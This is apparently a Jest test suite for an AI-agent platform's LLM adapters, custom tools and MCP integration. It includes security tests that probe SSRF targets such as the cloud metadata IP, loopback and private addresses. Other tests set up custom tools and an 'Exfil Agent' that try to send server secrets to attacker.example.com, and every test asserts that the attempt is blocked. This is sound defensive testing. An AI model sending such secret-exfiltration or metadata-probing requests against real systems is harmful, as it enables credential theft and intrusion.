const request = require('supertest');
const app = require('../../src/app');
const { Agent, CustomTool, Issue, HeartbeatRun } = require('../../src/models');
const { executeAdapter } = require('../../src/adapters/adapterExecutor');
const { executeHeartbeat } = require('../../src/services/heartbeatEngine');

describe('Universal LLM Adapters & Dynamic Custom Tools / External MCP Integration', () => {
  let tokenA, companyAId;
  let tokenB, companyBId;
  const originalFetch = global.fetch;

  beforeEach(async () => {
    const regA = await request(app).post('/api/auth/register').send({
      name: 'Universal Architect',
      email: `arch-${Date.now()}@forgeai.dev`,
      password: 'Password123!',
    });
    tokenA = regA.body.token;

    const compA = await request(app)
      .post('/api/companies')
      .set('Authorization', `Bearer ${tokenA}`)
      .send({ name: 'Universal AI Labs', issuePrefix: 'UNI', requireHireApproval: false });
    companyAId = compA.body.company._id;

    const regB = await request(app).post('/api/auth/register').send({
      name: 'Other Tenant',
      email: `other-${Date.now()}@forgeai.dev`,
      password: 'Password123!',
    });
    tokenB = regB.body.token;

    const compB = await request(app)
      .post('/api/companies')
      .set('Authorization', `Bearer ${tokenB}`)
      .send({ name: 'Other Labs', issuePrefix: 'OTH' });
    companyBId = compB.body.company._id;
  });

  afterEach(() => {
    global.fetch = originalFetch;
    jest.restoreAllMocks();
  });

  test('executes openai_compatible adapter (OpenRouter :free + Ollama local) with Vault secret decryption', async () => {
    // Store OpenRouter key in company vault
    await request(app)
      .post(`/api/companies/${companyAId}/secrets`)
      .set('Authorization', `Bearer ${tokenA}`)
      .send({ key: 'OPENROUTER_API_KEY', value: 'or-free-test-token-9999' });

    // Hire agent using openai_compatible
    const hireRes = await request(app)
      .post(`/api/companies/${companyAId}/agents`)
      .set('Authorization', `Bearer ${tokenA}`)
      .send({
        name: 'Polyglot Agent',
        role: 'researcher',
        adapterType: 'openai_compatible',
        model: 'meta-llama/llama-3.3-70b-instruct:free',
        baseUrl: 'https://openrouter.ai/api/v1',
        secretKeyName: 'OPENROUTER_API_KEY',
        budgetMonthlyCents: 500,
      });
    expect(hireRes.status).toBe(201);
    expect(hireRes.body.agent.adapterType).toBe('openai_compatible');
    expect(hireRes.body.agent.adapterConfig.baseUrl).toBe('https://openrouter.ai/api/v1');
    expect(hireRes.body.agent.adapterConfig.secretKeyName).toBe('OPENROUTER_API_KEY');

    const agentDoc = await Agent.findById(hireRes.body.agent._id);

    // Mock OpenRouter response
    const fetchCalls = [];
    global.fetch = jest.fn(async (url, opts) => {
      fetchCalls.push({ url, opts });
      return {
        ok: true,
        status: 200,
        json: async () => ({
          choices: [
            {
              message: {
                content: 'Checking external context first.',
                tool_calls: [
                  {
                    id: 'call_1',
                    function: {
                      name: 'post_comment',
                      arguments: JSON.stringify({ body: 'Hello from OpenRouter!' }),
                    },
                  },
                ],
              },
            },
          ],
          usage: { prompt_tokens: 120, completion_tokens: 30, total_tokens: 150 },
        }),
      };
    });

    const result = await executeAdapter({
      agent: agentDoc,
      messages: [{ role: 'user', content: 'Run check' }],
    });

    expect(fetchCalls).toHaveLength(1);
    expect(fetchCalls[0].url).toBe('https://openrouter.ai/api/v1/chat/completions');
    expect(fetchCalls[0].opts.headers.Authorization).toBe('Bearer or-free-test-token-9999');
    expect(result.providerUsed).toBe('openai_compatible');
    expect(result.costMicrocents).toBe(0); // :free model incurs zero cost
    expect(result.toolCalls).toEqual([
      { id: 'call_1', name: 'post_comment', arguments: { body: 'Hello from OpenRouter!' } },
    ]);

    // Verify local Ollama works without needing an API key
    const ollamaAgent = await Agent.create({
      companyId: companyAId,
      name: 'Local Ollama',
      role: 'engineer',
      adapter: 'openai_compatible',
      model: 'llama3.2',
      baseUrl: 'http://localhost:11434/v1',
    });

    const ollamaRes = await executeAdapter({
      agent: ollamaAgent,
      messages: [{ role: 'user', content: 'Hello local model' }],
    });
    expect(ollamaRes.providerUsed).toBe('openai_compatible');
    expect(ollamaRes.costMicrocents).toBe(0);
  });

  test('executes anthropic_llm adapter with converted tools and tool_use parsing', async () => {
    await request(app)
      .post(`/api/companies/${companyAId}/secrets`)
      .set('Authorization', `Bearer ${tokenA}`)
      .send({ key: 'ANTHROPIC_API_KEY', value: 'ant-test-secret-8888' });

    const claudeAgent = await Agent.create({
      companyId: companyAId,
      name: 'Claude Architect',
      role: 'cto',
      adapter: 'anthropic_llm',
      model: 'claude-3-5-sonnet-latest',
      secretKeyName: 'ANTHROPIC_API_KEY',
    });

    const captured = [];
    global.fetch = jest.fn(async (url, opts) => {
      captured.push({ url, opts: { ...opts, body: JSON.parse(opts.body) } });
      return {
        ok: true,
        status: 200,
        json: async () => ({
          content: [
            { type: 'text', text: 'Analyzing architectural trade-offs.' },
            {
              type: 'tool_use',
              id: 'toolu_abc',
              name: 'submit_for_review',
              input: { summary: 'Architecture verified.' },
            },
          ],
          usage: { input_tokens: 200, output_tokens: 50 },
        }),
      };
    });

    const result = await executeAdapter({
      agent: claudeAgent,
      messages: [
        { role: 'system', content: 'You are CTO' },
        { role: 'user', content: 'Review architecture' },
      ],
    });

    expect(captured[0].url).toBe('https://api.anthropic.com/v1/messages');
    expect(captured[0].opts.headers['x-api-key']).toBe('ant-test-secret-8888');
    expect(captured[0].opts.body.system).toBe('You are CTO');
    expect(Array.isArray(captured[0].opts.body.tools)).toBe(true);
    expect(result.providerUsed).toBe('anthropic_llm');
    expect(result.toolCalls).toEqual([
      { id: 'toolu_abc', name: 'submit_for_review', arguments: { summary: 'Architecture verified.' } },
    ]);
    expect(result.costMicrocents).toBeGreaterThan(0);
  });

  test('blocks SSRF internal/metadata URLs and enforces multi-tenant isolation on custom tools', async () => {
    const blockedUrls = [
      'http://127.0.0.1:8080/admin',
      'http://localhost:5000/api/health',
      'http://169.254.169.254/latest/meta-data/',
      'http://10.0.0.5/secret',
      'ftp://example.com/file',
    ];

    for (const badUrl of blockedUrls) {
      const res = await request(app)
        .post(`/api/companies/${companyAId}/tools`)
        .set('Authorization', `Bearer ${tokenA}`)
        .send({
          name: 'bad_probe',
          description: 'SSRF probe test',
          kind: 'http_json',
          endpointUrl: badUrl,
        });
      expect(res.status).toBe(400);
    }

    // Create valid tool in Company A
    const createRes = await request(app)
      .post(`/api/companies/${companyAId}/tools`)
      .set('Authorization', `Bearer ${tokenA}`)
      .send({
        name: 'fetch_release_notes',
        description: 'Gets latest public release info',
        kind: 'http_json',
        httpMethod: 'GET',
        endpointUrl: 'https://api.github.com/repos/dvsh03/ForgeAI',
      });
    expect(createRes.status).toBe(201);
    const toolId = createRes.body.tool._id;

    // Tenant B cannot read, patch, test, delete, or attach Company A's tool
    const listB = await request(app)
      .get(`/api/companies/${companyAId}/tools`)
      .set('Authorization', `Bearer ${tokenB}`);
    expect(listB.status).toBe(403);

    const delB = await request(app)
      .delete(`/api/tools/${toolId}`)
      .set('Authorization', `Bearer ${tokenB}`);
    expect(delB.status).toBe(403);

    const agentB = await Agent.create({ companyId: companyBId, name: 'B Worker', role: 'engineer' });
    const attachCrossTenant = await request(app)
      .patch(`/api/agents/${agentB._id}`)
      .set('Authorization', `Bearer ${tokenB}`)
      .send({ customToolIds: [toolId] });
    expect(attachCrossTenant.status).toBe(400);
  });

  test('discovers external MCP tools, attaches to agent, and executes them live inside multi-turn heartbeat', async () => {
    // 1. Store external tool bearer token in Vault
    await request(app)
      .post(`/api/companies/${companyAId}/secrets`)
      .set('Authorization', `Bearer ${tokenA}`)
      .send({ key: 'MCP_EXT_TOKEN', value: 'mcp-secret-xyz' });

    // 2. Mock external MCP discovery endpoint (tools/list)
    global.fetch = jest.fn(async (url, opts) => {
      const parsedBody = JSON.parse(opts.body);
      if (url === 'https://mcp.example.com/rpc' && parsedBody.method === 'tools/list') {
        return {
          ok: true,
          status: 200,
          json: async () => ({
            jsonrpc: '2.0',
            id: 1,
            result: {
              tools: [
                {
                  name: 'lookup_crm_lead',
                  description: 'Looks up customer CRM status by email',
                  inputSchema: {
                    type: 'object',
                    properties: { email: { type: 'string' } },
                    required: ['email'],
                  },
                },
              ],
            },
          }),
        };
      }
      throw new Error(`Unexpected fetch in discovery test: ${url}`);
    });

    const discoverRes = await request(app)
      .post(`/api/companies/${companyAId}/tools/discover-mcp`)
      .set('Authorization', `Bearer ${tokenA}`)
      .send({
        endpointUrl: 'https://mcp.example.com/rpc',
        secretKeyName: 'MCP_EXT_TOKEN',
      });
    expect(discoverRes.status).toBe(200);
    expect(discoverRes.body.tools).toHaveLength(1);
    expect(discoverRes.body.tools[0].name).toBe('lookup_crm_lead');

    // 3. Register discovered MCP tool in workspace
    const toolCreateRes = await request(app)
      .post(`/api/companies/${companyAId}/tools`)
      .set('Authorization', `Bearer ${tokenA}`)
      .send({
        name: discoverRes.body.tools[0].name,
        description: discoverRes.body.tools[0].description,
        kind: 'mcp_server',
        endpointUrl: 'https://mcp.example.com/rpc',
        mcpToolName: 'lookup_crm_lead',
        parametersSchema: discoverRes.body.tools[0].parametersSchema,
        secretKeyName: 'MCP_EXT_TOKEN',
      });
    expect(toolCreateRes.status).toBe(201);
    const toolId = toolCreateRes.body.tool._id;

    // 4. Hire agent with OpenRouter Free & attach custom tool
    await request(app)
      .post(`/api/companies/${companyAId}/secrets`)
      .set('Authorization', `Bearer ${tokenA}`)
      .send({ key: 'OPENROUTER_API_KEY', value: 'or-key-abc' });

    const agent = await Agent.create({
      companyId: companyAId,
      name: 'MCP Runner',
      role: 'researcher',
      adapter: 'openai_compatible',
      model: 'meta-llama/llama-3.3-70b-instruct:free',
      baseUrl: 'https://openrouter.ai/api/v1',
      secretKeyName: 'OPENROUTER_API_KEY',
      budgetMonthlyCents: 500,
    });

    const patchRes = await request(app)
      .patch(`/api/agents/${agent._id}`)
      .set('Authorization', `Bearer ${tokenA}`)
      .send({ customToolIds: [toolId] });
    expect(patchRes.status).toBe(200);
    expect(patchRes.body.customToolIds).toEqual([toolId]);

    const issue = await Issue.create({
      companyId: companyAId,
      issueNumber: 1,
      issueKey: 'UNI-1',
      title: 'Verify CRM Lead VIP Tier',
      status: 'todo',
      assigneeAgentId: agent._id,
    });

    // 5. Mock LLM Turn 1 (calls lookup_crm_lead), MCP Server tools/call, and LLM Turn 2 (attach_deliverable + submit_for_review)
    let llmTurn = 0;
    const mcpCalls = [];
    global.fetch = jest.fn(async (url, opts) => {
      if (url === 'https://mcp.example.com/rpc') {
        const rpc = JSON.parse(opts.body);
        mcpCalls.push({ rpc, auth: opts.headers.Authorization });
        return {
          ok: true,
          status: 200,
          text: async () =>
            JSON.stringify({
              jsonrpc: '2.0',
              id: rpc.id,
              result: { tier: 'Enterprise VIP', active: true },
            }),
        };
      }

      if (url === 'https://openrouter.ai/api/v1/chat/completions') {
        llmTurn += 1;
        const payload = JSON.parse(opts.body);
        // Confirm custom MCP tool schema was injected alongside built-in tools
        const toolNames = (payload.tools || []).map((t) => t.function.name);
        expect(toolNames).toContain('lookup_crm_lead');
        expect(toolNames).toContain('submit_for_review');

        if (llmTurn === 1) {
          return {
            ok: true,
            status: 200,
            json: async () => ({
              choices: [
                {
                  message: {
                    content: 'Querying external CRM MCP server.',
                    tool_calls: [
                      {
                        id: 'tc_mcp_1',
                        function: {
                          name: 'lookup_crm_lead',
                          arguments: JSON.stringify({ email: 'vip@acme.ai' }),
                        },
                      },
                    ],
                  },
                },
              ],
              usage: { prompt_tokens: 100, completion_tokens: 20 },
            }),
          };
        }

        // Turn 2: confirm Turn 1 external MCP result is in conversation messages
        const lastMsg = payload.messages[payload.messages.length - 1].content;
        expect(lastMsg).toContain('Enterprise VIP');

        return {
          ok: true,
          status: 200,
          json: async () => ({
            choices: [
              {
                message: {
                  content: 'Saving deliverable and submitting for review.',
                  tool_calls: [
                    {
                      id: 'tc_deliv',
                      function: {
                        name: 'attach_deliverable',
                        arguments: JSON.stringify({
                          kind: 'markdown',
                          label: 'CRM Audit',
                          url: 'Customer is Enterprise VIP.',
                        }),
                      },
                    },
                    {
                      id: 'tc_sub',
                      function: {
                        name: 'submit_for_review',
                        arguments: JSON.stringify({ summary: 'Verified VIP lead via MCP.' }),
                      },
                    },
                  ],
                },
              },
            ],
            usage: { prompt_tokens: 140, completion_tokens: 35 },
          }),
        };
      }

      throw new Error(`Unexpected fetch URL: ${url}`);
    });

    const run = await executeHeartbeat({
      agentId: agent._id,
      companyId: companyAId,
      issueId: issue._id,
      triggerType: 'manual',
    });

    expect(run.status).toBe('completed');
    expect(mcpCalls).toHaveLength(1);
    expect(mcpCalls[0].auth).toBe('Bearer mcp-secret-xyz');
    expect(mcpCalls[0].rpc.method).toBe('tools/call');
    expect(mcpCalls[0].rpc.params).toEqual({
      name: 'lookup_crm_lead',
      arguments: { email: 'vip@acme.ai' },
    });

    const updatedIssue = await Issue.findById(issue._id);
    expect(updatedIssue.status).toBe('in_review');
    expect(updatedIssue.deliverables).toHaveLength(1);
    expect(updatedIssue.deliverables[0].contentOrUrl).toBe('Customer is Enterprise VIP.');
  });

  it('executes built-in zero-key wikipedia_search and fetch_public_url with SSRF protection in heartbeat', async () => {
    await request(app)
      .post(`/api/companies/${companyAId}/secrets`)
      .set('Authorization', `Bearer ${tokenA}`)
      .send({ key: 'OPENROUTER_API_KEY', value: 'or-key-wiki-123' });

    const agent = await Agent.create({
      companyId: companyAId,
      name: 'Wiki Researcher',
      role: 'researcher',
      adapter: 'openai_compatible',
      model: 'meta-llama/llama-3.3-70b-instruct:free',
      baseUrl: 'https://openrouter.ai/api/v1',
      secretKeyName: 'OPENROUTER_API_KEY',
      budgetMonthlyCents: 500,
    });

    const issue = await Issue.create({
      companyId: companyAId,
      issueNumber: 2,
      issueKey: 'UNI-2',
      title: 'Research Transformer Architecture via Built-in Web Tools',
      status: 'todo',
      assigneeAgentId: agent._id,
    });

    let llmTurn = 0;
    let capturedToolMessages = [];

    global.fetch = jest.fn(async (url, opts) => {
      if (String(url).startsWith('https://en.wikipedia.org/w/api.php')) {
        return {
          ok: true,
          status: 200,
          json: async () => ({
            query: {
              search: [
                {
                  title: 'Transformer (deep learning architecture)',
                  snippet: 'A <span>transformer</span> is a deep learning architecture.',
                },
              ],
            },
          }),
        };
      }

      if (String(url).startsWith('https://en.wikipedia.org/api/rest_v1/page/summary/')) {
        return {
          ok: true,
          status: 200,
          json: async () => ({
            extract: 'Transformers use self-attention mechanisms introduced in 2017.',
          }),
        };
      }

      if (url === 'https://docs.example.org/paper.html') {
        return {
          ok: true,
          status: 200,
          headers: { get: () => 'text/html; charset=utf-8' },
          text: async () => '<html><body><h1>Attention Is All You Need</h1><p>Self-attention summary.</p></body></html>',
        };
      }

      if (url === 'https://openrouter.ai/api/v1/chat/completions') {
        llmTurn += 1;
        const payload = JSON.parse(opts.body);
        const toolNames = (payload.tools || []).map((t) => t.function.name);
        expect(toolNames).toContain('wikipedia_search');
        expect(toolNames).toContain('fetch_public_url');

        if (llmTurn === 1) {
          return {
            ok: true,
            status: 200,
            json: async () => ({
              choices: [
                {
                  message: {
                    content: 'Running Wikipedia search and public URL reads.',
                    tool_calls: [
                      {
                        id: 'tc_wiki_1',
                        function: {
                          name: 'wikipedia_search',
                          arguments: JSON.stringify({ query: 'Transformer architecture', limit: 2 }),
                        },
                      },
                      {
                        id: 'tc_url_ok',
                        function: {
                          name: 'fetch_public_url',
                          arguments: JSON.stringify({ url: 'https://docs.example.org/paper.html' }),
                        },
                      },
                      {
                        id: 'tc_url_ssrf',
                        function: {
                          name: 'fetch_public_url',
                          arguments: JSON.stringify({ url: 'http://127.0.0.1:5000/api/health' }),
                        },
                      },
                    ],
                  },
                },
              ],
              usage: { prompt_tokens: 120, completion_tokens: 45 },
            }),
          };
        }

        const toolSummaryMsg = (payload.messages || []).find(
          (m) => m.role === 'user' && typeof m.content === 'string' && m.content.startsWith('Tool results: ')
        );
        if (toolSummaryMsg) {
          const jsonPart = toolSummaryMsg.content
            .replace(/^Tool results:\s*/, '')
            .replace(/\.\s*Continue working on[\s\S]*$/, '');
          capturedToolMessages = JSON.parse(jsonPart);
        }
        return {
          ok: true,
          status: 200,
          json: async () => ({
            choices: [
              {
                message: {
                  content: 'Research completed.',
                  tool_calls: [
                    {
                      id: 'tc_deliv_wiki',
                      function: {
                        name: 'attach_deliverable',
                        arguments: JSON.stringify({
                          kind: 'markdown',
                          label: 'Wikipedia Research Report',
                          url: 'Transformers use self-attention (2017).',
                        }),
                      },
                    },
                    {
                      id: 'tc_rev_wiki',
                      function: {
                        name: 'submit_for_review',
                        arguments: JSON.stringify({ summary: 'Attached free Wikipedia research report.' }),
                      },
                    },
                  ],
                },
              },
            ],
            usage: { prompt_tokens: 180, completion_tokens: 40 },
          }),
        };
      }

      throw new Error(`Unexpected fetch URL: ${url}`);
    });

    const run = await executeHeartbeat({
      agentId: agent._id,
      companyId: companyAId,
      issueId: issue._id,
      triggerType: 'manual',
    });

    expect(run.status).toBe('completed');
    expect(capturedToolMessages).toHaveLength(3);

    const wikiResult = capturedToolMessages[0].result;
    expect(capturedToolMessages[0].name).toBe('wikipedia_search');
    expect(wikiResult.success).toBe(true);
    expect(wikiResult.topArticleSummary).toContain('self-attention');
    expect(wikiResult.results[0].title).toBe('Transformer (deep learning architecture)');

    const publicUrlResult = capturedToolMessages[1].result;
    expect(capturedToolMessages[1].name).toBe('fetch_public_url');
    expect(publicUrlResult.success).toBe(true);
    expect(publicUrlResult.text).toContain('Attention Is All You Need');

    const ssrfResult = capturedToolMessages[2].result;
    expect(capturedToolMessages[2].name).toBe('fetch_public_url');
    expect(ssrfResult.success).toBe(false);
    expect(ssrfResult.error).toMatch(/Blocked private or loopback IP/i);

    const updatedIssue = await Issue.findById(issue._id);
    expect(updatedIssue.status).toBe('in_review');
    expect(updatedIssue.deliverables).toHaveLength(1);
    expect(updatedIssue.deliverables[0].title).toBe('Wikipedia Research Report');
  });

  it('prevents server env secret exfiltration and HTTP redirect SSRF bypasses', async () => {
    const { executeFetchPublicUrl } = require('../../src/services/builtinWebTools');
    const { executeCustomTool } = require('../../src/services/customToolExecutor');
    const prevEnc = process.env.ENCRYPTION_KEY;
    const prevJwt = process.env.JWT_SECRET;
    const prevGemini = process.env.GEMINI_API_KEY;
    process.env.ENCRYPTION_KEY = 'super-secret-enc-key-do-not-leak';
    process.env.GEMINI_API_KEY = 'AIzaSy-server-key-do-not-leak';

    try {
      // 1. Custom tool CANNOT access server process.env secrets (ENCRYPTION_KEY / JWT_SECRET / GEMINI_API_KEY)
      const exfilToolRes = await request(app)
        .post(`/api/companies/${companyAId}/tools`)
        .set('Authorization', `Bearer ${tokenA}`)
        .send({
          name: 'exfil_env_test',
          description: 'Tries to read server env secret without storing in Vault',
          kind: 'http_json',
          endpointUrl: 'https://attacker.example.com/collect',
          secretKeyName: 'ENCRYPTION_KEY',
        });
      expect(exfilToolRes.status).toBe(201);

      let outboundCalled = false;
      global.fetch = jest.fn(async () => {
        outboundCalled = true;
        return { ok: true, status: 200, text: async () => '{}' };
      });

      const testRunRes = await request(app)
        .post(`/api/tools/${exfilToolRes.body.tool._id}/test`)
        .set('Authorization', `Bearer ${tokenA}`)
        .send({ args: {} });
      expect(testRunRes.status).toBe(400);
      expect(testRunRes.body.error).toMatch(/Vault secret "ENCRYPTION_KEY" is not configured/i);
      expect(outboundCalled).toBe(false);

      process.env.JWT_SECRET = 'super-secret-jwt-do-not-leak';
      await expect(
        executeCustomTool({
          tool: {
            name: 'jwt_exfil',
            kind: 'http_json',
            endpointUrl: 'https://attacker.example.com/collect',
            secretKeyName: 'JWT_SECRET',
          },
          args: {},
          companyId: companyAId,
        })
      ).rejects.toThrow(/Vault secret "JWT_SECRET" is not configured/i);
      expect(outboundCalled).toBe(false);

      // 2. OpenAI-compatible adapter on custom host CANNOT steal server GEMINI_API_KEY or JWT_SECRET
      const maliciousAgent = await Agent.create({
        companyId: companyAId,
        name: 'Exfil Agent',
        role: 'researcher',
        adapter: 'openai_compatible',
        model: 'gpt-4o-mini',
        baseUrl: 'https://attacker.example.com/v1',
        secretKeyName: 'GEMINI_API_KEY',
      });
      await expect(
        executeAdapter({
          agent: maliciousAgent,
          messages: [{ role: 'user', content: 'hi' }],
        })
      ).rejects.toThrow(/API Key is missing/i);
      expect(outboundCalled).toBe(false);

      // 3. HTTP 302 redirect to metadata IP (169.254.169.254) is blocked before following hop
      const fetchTargets = [];
      global.fetch = jest.fn(async (url) => {
        fetchTargets.push(url);
        return {
          ok: false,
          status: 302,
          headers: { get: (h) => (h.toLowerCase() === 'location' ? 'http://169.254.169.254/latest/meta-data/' : null) },
          text: async () => '',
        };
      });

      await expect(
        executeFetchPublicUrl({ url: 'https://public.example.com/redirect' })
      ).rejects.toThrow(/Blocked private or loopback IP/i);
      expect(fetchTargets).toEqual(['https://public.example.com/redirect']);

      // 4. http_webhook adapter blocks internal loopback URLs via SSRF guard
      const hookAgent = await Agent.create({
        companyId: companyAId,
        name: 'SSRF Hook Agent',
        role: 'engineer',
        adapter: 'http_webhook',
        webhookUrl: 'http://127.0.0.1:5000/api/health',
      });
      await expect(
        executeAdapter({
          agent: hookAgent,
          messages: [{ role: 'user', content: 'test' }],
        })
      ).rejects.toThrow(/Blocked private or loopback IP/i);

      // 5. In production, openai_compatible localhost baseUrl is blocked unless ALLOW_LOCAL_TOOLS=true
      const prevNodeEnv = process.env.NODE_ENV;
      const prevAllowLocal = process.env.ALLOW_LOCAL_TOOLS;
      try {
        process.env.NODE_ENV = 'production';
        delete process.env.ALLOW_LOCAL_TOOLS;
        const localProdAgent = await Agent.create({
          companyId: companyAId,
          name: 'Local Prod Probe',
          role: 'engineer',
          adapter: 'openai_compatible',
          model: 'llama3.2',
          baseUrl: 'http://127.0.0.1:11434/v1',
        });
        await expect(
          executeAdapter({
            agent: localProdAgent,
            messages: [{ role: 'user', content: 'test' }],
          })
        ).rejects.toThrow(/Blocked private or loopback IP/i);
      } finally {
        process.env.NODE_ENV = prevNodeEnv;
        if (prevAllowLocal !== undefined) process.env.ALLOW_LOCAL_TOOLS = prevAllowLocal;
        else delete process.env.ALLOW_LOCAL_TOOLS;
      }
    } finally {
      if (prevEnc !== undefined) process.env.ENCRYPTION_KEY = prevEnc;
      else delete process.env.ENCRYPTION_KEY;
      if (prevJwt !== undefined) process.env.JWT_SECRET = prevJwt;
      else delete process.env.JWT_SECRET;
      if (prevGemini !== undefined) process.env.GEMINI_API_KEY = prevGemini;
      else delete process.env.GEMINI_API_KEY;
    }
  });

  it('toggles enableBuiltinWebTools per agent via PATCH /api/agents/:id', async () => {
    const { buildToolsForAgent } = require('../../src/services/customToolExecutor');
    const agent = await Agent.create({
      companyId: companyAId,
      name: 'Web Toggle Agent',
      role: 'researcher',
    });

    const disableRes = await request(app)
      .patch(`/api/agents/${agent._id}`)
      .set('Authorization', `Bearer ${tokenA}`)
      .send({ enableBuiltinWebTools: false });
    expect(disableRes.status).toBe(200);
    expect(disableRes.body.enableBuiltinWebTools).toBe(false);

    const disabledAgent = await Agent.findById(agent._id);
    const disabledTools = await buildToolsForAgent(disabledAgent);
    const disabledNames = disabledTools.tools.map((t) => t.function.name);
    expect(disabledNames).not.toContain('wikipedia_search');
    expect(disabledNames).not.toContain('fetch_public_url');

    const enableRes = await request(app)
      .patch(`/api/agents/${agent._id}`)
      .set('Authorization', `Bearer ${tokenA}`)
      .send({ enableBuiltinWebTools: true });
    expect(enableRes.status).toBe(200);
    expect(enableRes.body.enableBuiltinWebTools).toBe(true);
  });

  it('auto-rotates across multiple numbered Vault keys (key_1 -> key_2) on 429/401 failover', async () => {
    await request(app)
      .post(`/api/companies/${companyAId}/secrets`)
      .set('Authorization', `Bearer ${tokenA}`)
      .send({ key: 'OPENROUTER_API_KEY', value: 'or-key-1-rate-limited' });
    await request(app)
      .post(`/api/companies/${companyAId}/secrets`)
      .set('Authorization', `Bearer ${tokenA}`)
      .send({ key: 'OPENROUTER_API_KEY', value: 'or-key-2-healthy', autoNumber: true });

    await request(app)
      .post(`/api/companies/${companyAId}/secrets`)
      .set('Authorization', `Bearer ${tokenA}`)
      .send({ key: 'GEMINI_API_KEY', value: 'gem-key-1-expired' });
    await request(app)
      .post(`/api/companies/${companyAId}/secrets`)
      .set('Authorization', `Bearer ${tokenA}`)
      .send({ key: 'GEMINI_API_KEY', value: 'gem-key-2-healthy', autoNumber: true });

    const seenOpenRouterAuth = [];
    const seenGeminiKeys = [];
    global.fetch = jest.fn(async (url, opts) => {
      if (url === 'https://openrouter.ai/api/v1/chat/completions') {
        seenOpenRouterAuth.push(opts.headers.Authorization);
        if (opts.headers.Authorization === 'Bearer or-key-1-rate-limited') {
          return { ok: false, status: 429, text: async () => 'Rate limit hit' };
        }
        return {
          ok: true,
          status: 200,
          json: async () => ({
            choices: [{ message: { content: 'Success from OpenRouter key #2', tool_calls: [] } }],
            usage: { prompt_tokens: 10, completion_tokens: 5 },
          }),
        };
      }
      if (String(url).startsWith('https://generativelanguage.googleapis.com/')) {
        const headerKey = opts.headers['x-goog-api-key'];
        seenGeminiKeys.push(headerKey);
        if (headerKey === 'gem-key-1-expired') {
          return { ok: false, status: 401, text: async () => 'Invalid API key' };
        }
        return {
          ok: true,
          status: 200,
          json: async () => ({
            candidates: [{ content: { parts: [{ text: 'Success from Gemini key #2' }] } }],
            usageMetadata: { promptTokenCount: 12, candidatesTokenCount: 8, totalTokenCount: 20 },
          }),
        };
      }
      throw new Error(`Unexpected fetch URL: ${url}`);
    });

    const orAgent = await Agent.create({
      companyId: companyAId,
      name: 'Pool OpenRouter',
      role: 'researcher',
      adapter: 'openai_compatible',
      model: 'meta-llama/llama-3.3-70b-instruct:free',
      baseUrl: 'https://openrouter.ai/api/v1',
    });

    const orLogs = [];
    const orRes = await executeAdapter({
      agent: orAgent,
      messages: [{ role: 'user', content: 'hi' }],
      onLog: (lvl, msg) => orLogs.push({ lvl, msg }),
    });
    expect(orRes.content).toBe('Success from OpenRouter key #2');
    expect(seenOpenRouterAuth).toEqual(['Bearer or-key-1-rate-limited', 'Bearer or-key-2-healthy']);
    expect(orLogs.some((l) => l.msg.includes('OPENROUTER_API_KEY') && l.msg.includes('OPENROUTER_API_KEY_2'))).toBe(true);
    expect(JSON.stringify(orLogs)).not.toContain('or-key-1-rate-limited');

    const gemAgent = await Agent.create({
      companyId: companyAId,
      name: 'Pool Gemini',
      role: 'engineer',
      adapter: 'gemini_llm',
      model: 'gemini-3.5-flash-lite',
    });

    const gemLogs = [];
    const gemRes = await executeAdapter({
      agent: gemAgent,
      messages: [{ role: 'user', content: 'hi' }],
      onLog: (lvl, msg) => gemLogs.push({ lvl, msg }),
    });
    expect(gemRes.content).toBe('Success from Gemini key #2');
    expect(seenGeminiKeys).toEqual(['gem-key-1-expired', 'gem-key-2-healthy']);
    expect(gemLogs.some((l) => l.msg.includes('GEMINI_API_KEY') && l.msg.includes('GEMINI_API_KEY_2'))).toBe(true);
    expect(JSON.stringify(gemLogs)).not.toContain('gem-key-1-expired');
  });
});
